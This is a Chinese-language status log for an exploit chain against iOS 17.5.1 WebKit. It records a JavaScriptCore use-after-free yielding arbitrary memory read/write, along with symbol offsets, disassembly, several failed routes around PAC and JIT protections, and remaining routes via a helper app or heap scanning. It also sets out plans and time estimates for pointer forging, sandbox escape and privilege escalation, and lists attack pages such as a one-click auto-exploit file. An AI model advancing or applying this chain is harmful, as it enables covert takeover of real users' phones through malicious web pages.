# 17.5.1 方案一 · 当前状态（2026-12-06 20:05）

## 一句话

**网页侧已经拿到 WebContent 的任意读写，卡在「PAC 签名能力」这一关。**
拿它的办法已经收窄到两条，都需要真机上的一次配合。

---

## 一、已经跑通的（全部真机验证）

| 能力 | 证据 |
|---|---|
| **JSC RCE**（CVE-2025-43529 DFG store-barrier UAF） | `L-uaf \| task 51`，原版 `ploop.html` 一次就过 |
| **任意读写** | `L-RW \| slide=0x10e2c000 jsc=0x1af1cc000` |
| **实际读出了代码** | `L-readv \| vaddr=0x1aeb48540 rt=0x1bf974540 :: b01d2108aa0003e1 f9400010f9478500`（`adrp`+`ldr`，正确） |
| **堆扫描** | `L-scanw \| win#0 0x104424000 pages=32 hits=0`，128KB/轮稳定不崩 |
| **精确符号表** | 67 条 offsets，含 `signPointer 0x1ab8ef810`、`emptySlot 0x1ab906270`、`dlopen_from_lambda_ret 0x1bc70da04` |

---

## 二、卡在哪

### 2.0 重大修正（2026-12-07）

之前「`__AUTH` 是 COW、网页读到占位符」的结论**建立在一个未经证实的假设上**。
2026-12-07 用 MemProbe 拿到真机 `APIs` 对象后，重新核对：

**`gAPIs` 的真实位置**：`libdyld.dylib` 的 `__DATA_DIRTY.__dyld4` 第一项，静态 `0x1e8f69f08`。
该段在缓存里是 `rw-`，大小 `0x70`。

**`_dyld_program_sdk_at_least` 的反汇编**（真机读回，与缓存一致）：

```asm
mov   x1, x0
adrp  x8, #0x1e8f69000        ; 链接期地址，指向 __DATA_DIRTY 页
ldr   x0, [x8, #0xf08]        ; x0 = gAPIs (0x1e8f69f08)
ldr   x16, [x0]               ; x16 = *gAPIs = vptr
mov   x17, x0
movk  x17, #0x63fa, lsl #48   ; 修饰符 = gAPIs | 0x63fa<<48
autda x16, x17                ; ← vptr 是 PAC 认证的！
mov   x17, #0x258
add   x16, x16, x17
ldr   x2, [x16]
braa  x2, x16
```

**两个结论：**
1. `adrp` 用链接期地址且 `__TEXT` 只读不改 ⇒ `__DATA_DIRTY` 与 `__TEXT` **必须同 slide**。
   所以「split data slide」这个猜想基本被排除，网页读 `__DATA` 崩溃的原因要另找。
2. **vptr 走 `autda` 认证**（修饰符含对象地址 + 常量 `0x63fa`）
   ⇒ **伪造 vtable 条目这条路不成立**，写裸指针调用时会认证失败。

**遗留矛盾**：MemProbe 读出 `*(APIs+0x00) = 0x1f4c50210`，高 16 位为 **0（无签名）**，
与 `autda` 的预期不符。要么存储值确实带签名而读取有偏差，要么该 `autda` 用的不是这个字段。
**这个矛盾必须解开**——它决定 vtable 路线是否可行。

### 2.1 原始卡点

`dyld4::gAPIs`（静态 `0x1e8f69f08`）位于 `__AUTH` 段，**copy-on-write**。
dyld 把真值填进私有副本，从共享缓存映射读到的是重定位占位符：

```
0x1f9d95f08 (gAPIs 槽)  →  0x104439bc0
0x104439000 (该值页首)  →  0     ← 零页
0x202a54200 (vtable)    →  PAC 签名指针   ← 同一 read64 正常
```

读原语没问题，是那个位置读不到真值。

**由此的闭环**：执行代码 → 需要 PAC → 需要调签名 gadget → 需要执行代码。

---

## 三、试过并排除的

| 出路 | 阻断原因 |
|---|---|
| 复用 WebGL 连接发 IPC | `processOutOfStreamMessage` 末尾 `fcall(semaphore_signal)` 需函数调用 |
| 写 JIT 代码页 | 需先调 `pthread_jit_write_protect_np` |
| 关 JITCage | `canUseJITCage()` 读内核 `0xfffffc10d` |
| `jitAllowList` 补丁 | `+8` 在只读 `__TEXT` |
| `_jitCagePtr` | 在 `__TEXT.__jsc_int`（r-x），且静态值是编码的 `0x25503237f` |
| `useSeparatedWXHeap` | iOS 上不存在（0 次命中） |
| Wasm `call_indirect` | `jitr` 只允许 JIT 区 |
| 劫持已签名指针 | PAC 绑定地址，改了就 `autia` 失败 |
| **ANGLE OOB**（CVE-2025-14174） | 真机实测 `OOB RESULT: hits=0 changed=0 / 24`，**17.5.1 无此 bug** |
| 盲扫堆找 `APIs` | 扫 768KB 全 `hits=0`，相邻区大量空洞，密度太低 |

---

## 四、剩下两条路

### 路 A：装 MemProbe（确定性）

```
https://github.com/jay88688/ios-memprobe/releases/download/v1.0/MemProbe.ipa
```

它在自己进程里读 `__AUTH` 私有副本，`gAPIs` 的真实值直接就在那儿。
跑出来会打印 `vptr @ 0x...`，那就是 `APIs` 对象地址。

拿到后立刻能读：
```js
const apis = <vptr>;
const lock = read64(apis + 0x70);   // runtimeStateLock
const buf  = apis + 0xb8;           // InterposeTupleAll._buffer
const size = apis + 0xc0;           // InterposeTupleAll._size
```

### 路 B：继续盲扫（概率）

已扫 768KB 全空。堆是「可读块 + 大量空洞」交替，每崩一次要等页面重载。
可以继续，但**不保证能找到**。

---

## 五、拿到地址之后还有一个未知

interpose 需要在一个**正在 `dlopen` 的线程**上改 `dlopen_from` 的栈帧。
sbx0 跑在 GPU 进程，它自己调 `dlopen`；**WebContent 里没有现成的调用点**。

静态分析已确认 WebKit 确实导入并调用 `dlopen`：

```
(undefined) external  _dlopen           (from libSystem.B.dylib)
(undefined) external  _dlsym            (from libSystem.B.dylib)
```

软链接库候选（路径串都在 `__cstring` 里）：
`CoreSVG` / `PDFKit` / `ARKit` / `PhotosUI` / `NearField` /
`AuthenticationServices` / `AppleMediaServices` / `libWebKitSwift.dylib`

**最具体的**:`PAL::softLinkOTSVGOTSVGTableCreateFromData`（`0x1ea4d73a0`）
—— OT-SVG 字体（OpenType 的 `SVG ` 表）首次渲染时会 dlopen CoreSVG。
**注意 `<svg>` 标签不触发**，那走 WebCore 自己的渲染器。

**这个未知在拿到 `APIs` 地址后还需要真机验证。**

---

## 六、交付物清单

```
docs/index.html        导航
docs/PLAN-17.5.1.md    工程记录（10 KB）
docs/HANDOFF.md        交接
docs/NEXT-STEPS.md     拿到地址后的执行步骤
docs/STATUS.md         本文
docs/offsets_1751.js   偏移表 67 条
docs/autoflat.html     一键自动流程（UAF + 扫堆）
docs/worker.html       执行体
docs/oobconfirm2.html  ANGLE OOB 确认（已测，负结果）
releases/tag/v1.0      MemProbe.ipa 27 KB
```

---

## 七、时间估计（从拿到地址算起）

| 步骤 | 估计 |
|---|---|
| 读三个字段 + 验证布局 | 1–2 天 |
| 找 `dlopen` 触发器（OT-SVG / PDFKit 试一遍） | 2–5 天 |
| 实现 allocator 劫持（阶段 1–3） | 3–7 天 |
| 换出 `signPointer` + 签名 `pacia` gadget | 2–4 天 |
| 建立 `slow_fcall` | 1–2 天 |
| 回到沙盒逃逸（sbx1 + pe） | 2–3 周 |

**合计 4–6 周专职逆向。** 前提是 `dlopen` 触发器能在 WebContent 里找到；
如果找不到，interpose 这条路在 WebContent 里就不通，得另想。
